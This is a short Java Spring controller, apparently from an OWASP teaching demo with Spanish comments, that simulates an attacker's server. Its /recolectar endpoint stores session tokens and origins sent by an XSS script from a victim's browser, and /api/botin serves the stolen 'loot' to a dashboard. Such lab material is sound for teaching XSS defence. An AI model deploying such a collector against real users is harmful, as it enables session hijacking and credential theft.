package com.equipo.owasp.atacante;

import org.springframework.http.ResponseEntity;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.RestController;

import java.time.LocalTime;
import java.time.format.DateTimeFormatter;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.CopyOnWriteArrayList;

/**
 * Servidor que simula la infraestructura del atacante. Expone dos rutas:
 * /recolectar, que recibe los datos que envía el script XSS desde el navegador de la víctima,
 * y /api/botin, que entrega esos datos al panel para mostrarlos.
 */
@RestController
public class AtacanteControlador {

    // Formato fijo de hora. LocalTime.toString() omite los segundos cuando valen cero.
    private static final DateTimeFormatter FORMATO_HORA = DateTimeFormatter.ofPattern("HH:mm:ss");

    private final List<Map<String, String>> botin = new CopyOnWriteArrayList<>();

    @GetMapping("/recolectar")
    public ResponseEntity<Void> recolectar(
            @RequestParam(required = false) String token,
            @RequestParam(required = false) String origen) {

        Map<String, String> item = new LinkedHashMap<>();
        item.put("hora", LocalTime.now().format(FORMATO_HORA));
        item.put("token", token == null ? "(vacío)" : token);
        item.put("origen", origen == null ? "(desconocido)" : origen);
        botin.add(0, item); // El registro más reciente se muestra primero.

        return ResponseEntity.noContent().build();
    }

    @GetMapping("/api/botin")
    public List<Map<String, String>> botin() {
        return botin;
    }
}
